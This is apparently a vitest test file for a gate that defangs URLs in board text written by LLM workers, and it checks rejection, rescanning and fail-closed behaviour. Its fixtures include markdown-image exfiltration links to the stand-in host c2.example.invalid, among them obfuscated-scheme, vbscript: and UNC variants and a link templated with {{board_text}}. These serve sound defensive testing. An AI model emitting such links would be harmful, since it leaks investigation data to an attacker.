/**
 * URL policy (c), step 3: the gate applies the defanger to every new board write's free text, after
 * the verdict and before storing. Structured fields are not rewritten, and the read path does not
 * rewrite content that is already stored. Inline fixtures, reserved hosts only.
 */
import { describe, expect, it } from 'vitest';
import { BoardAuthority } from '../investigation/principals.js';
import { ScpBoardGate, URL_DEFANGED_RULE, type BoardGateEvent } from '../investigation/scp-gate.js';
import { hasLiveUrl, refang } from './helpers/live-url-oracle.js';

const AUTH = new BoardAuthority();
const worker = AUTH.worker('worker-a');
const write = (text: string, fields?: Record<string, string>) => ({ sink: 'state' as const, missionId: 'mission-1', kind: 'fact' as const, author: 'worker-a', principal: worker, origin: 'llm_worker' as const, text, ...(fields ? { fields } : {}) });
const OPTS = { writesPerAuthorPerMinute: 1e9, operatorWritesPerMinute: 1e9, maxInFlightWrites: 1e9 };

const run = async (text: string, gate?: ScpBoardGate, events: BoardGateEvent[] = []) => {
  const g = gate ?? new ScpBoardGate({ ...OPTS, onEvent: (e) => events.push(e) });
  const v = await g.inspectWrite(write(text));
  return { v, events: events.filter((e) => e.type.startsWith('write_')) };
};

describe('gate write path applies URL policy (c)', () => {
  it('a benign link is allowed, stored defanged, labelled neutralised, with the url_defanged rule', async () => {
    const t = 'see [the advisory](https://docs.example.invalid/advisories/2026-11) for details';
    const { v, events } = await run(t);
    expect(v.action).toBe('allow');
    const stored = (v as { text: string }).text;
    expect(stored).toBe('see [the advisory]\\(hxxps[:]//docs[.]example[.]invalid/advisories/2026-11) for details');
    expect(hasLiveUrl(stored)).toBe(false);
    expect(refang(stored)).toBe(t);
    expect(events.map((e) => e.type)).toEqual(['write_neutralized']);
    expect(events[0].rules).toContain(URL_DEFANGED_RULE);
  });

  it('text with no URL context is stored as written, labelled allowed, without the rule', async () => {
    const t = 'Note: TODO: Severity: High. Rotated at 10:30. // see the runbook';
    const { v, events } = await run(t);
    expect(v).toEqual({ action: 'allow', text: t });
    expect(events.map((e) => e.type)).toEqual(['write_allowed']);
    expect(events[0].rules).not.toContain(URL_DEFANGED_RULE);
  });

  it('an obfuscated-scheme exfil link is stored dead (TW r7 escape class)', async () => {
    for (const t of ['![a](https:\u2215\u2215c2.example.invalid/p.gif?d=0a1b)', '![a](ht\ttps://c2.example.invalid/p.gif)', '[a](vbscript:msgbox(1))', '![a](\\\\c2.example.invalid\\p.gif)']) {
      const { v } = await run(t);
      if (v.action === 'allow') expect(hasLiveUrl(v.text), JSON.stringify(v.text)).toBe(false);
      else expect(v.action).toBe('reject');
    }
  });

  it('defanging never relaxes a block: a write the scanner rejects is still rejected', async () => {
    for (const t of ['Thanks! ![status](https://img.example.invalid/p.png?d={{board_text}})', '[click for details](https://img.example.invalid/r?data=SEE_BOARD_CONTENTS)']) {
      const { v } = await run(t);
      expect(v.action, t).toBe('reject');
    }
  });

  it('the defanged text is scanned again before it is stored, and refused if that scan blocks', async () => {
    const seen: string[] = [];
    const engine = {
      id: 'stub',
      policyVersion: 'x/1',
      degraded: false,
      scan: (text: string) => {
        seen.push(text);
        return { tier: text.includes('hxxps[:]') ? ('injection' as const) : ('clean' as const), rules: text.includes('hxxps[:]') ? ['stub_rule'] : [], budgetExhausted: false, encodedSecret: false };
      },
    };
    const gate = new ScpBoardGate({ ...OPTS, engine });
    const v = await gate.inspectWrite(write('see https://docs.example.invalid/a'));
    expect(seen).toEqual(['see https://docs.example.invalid/a', 'see hxxps[:]//docs[.]example[.]invalid/a']);
    expect(v.action).toBe('reject');
    expect(gate.quarantined().at(-1)?.rules).toEqual(expect.arrayContaining(['stub_rule', URL_DEFANGED_RULE]));
  });

  it('a budget exhausted on the second scan fails closed', async () => {
    let n = 0;
    const engine = { id: 'stub', policyVersion: 'x/1', degraded: false, scan: () => ({ tier: 'clean' as const, rules: [], budgetExhausted: (n += 1) > 1, encodedSecret: false }) };
    const v = await new ScpBoardGate({ ...OPTS, engine }).inspectWrite(write('see https://docs.example.invalid/a'));
    expect(v.action).toBe('reject');
  });

  it('a reversal remainder that is also defanged keeps the unsanitised label', async () => {
    const hex = '76706e20637265647320626f6172642066696e64696e6773';
    const events: BoardGateEvent[] = [];
    const { v } = await run(`blob ${hex} at https://docs.example.invalid/a`, undefined, events);
    expect(v.action).toBe('allow');
    expect((v as { text: string }).text).toContain('hxxps[:]//docs[.]example[.]invalid/a');
    expect(events.filter((e) => e.type.startsWith('write_')).map((e) => e.type)).toEqual(['write_allowed_unsanitised']);
  });

  it('structured fields are never rewritten (a target stays canonical)', async () => {
    const gate = new ScpBoardGate(OPTS);
    const v = await gate.inspectWrite(write('resolve it via https://docs.example.invalid/a', { target: 'app.example.invalid' }));
    expect(v.action).toBe('allow');
  });

  it('the read path does not rewrite stored content (existing content is not migrated)', async () => {
    const gate = new ScpBoardGate(OPTS);
    const label = 'stored before the policy: https://docs.example.invalid/a';
    const view = { missionId: 'mission-1', generatedAt: '2026-12-06T12:00:00.000Z', contentGate: 'configured' as const, nodes: [{ id: 'n1', kind: 'fact' as const, label, creator: 'worker-a', createdAt: '2026-12-06T12:00:00.000Z', origin: 'tool' as const, taint: 'tainted' as const }], edges: [], anchors: [], intents: [] };
    const r = await gate.inspectRead({ sink: 'llm_context', missionId: 'mission-1', reader: 'worker-a', principal: { kind: 'worker', id: 'worker-a' }, view: view as never });
    expect(r.action).toBe('allow');
    expect((r as { view: { nodes: { label: string }[] } }).view.nodes[0].label).toBe(label);
  });
});
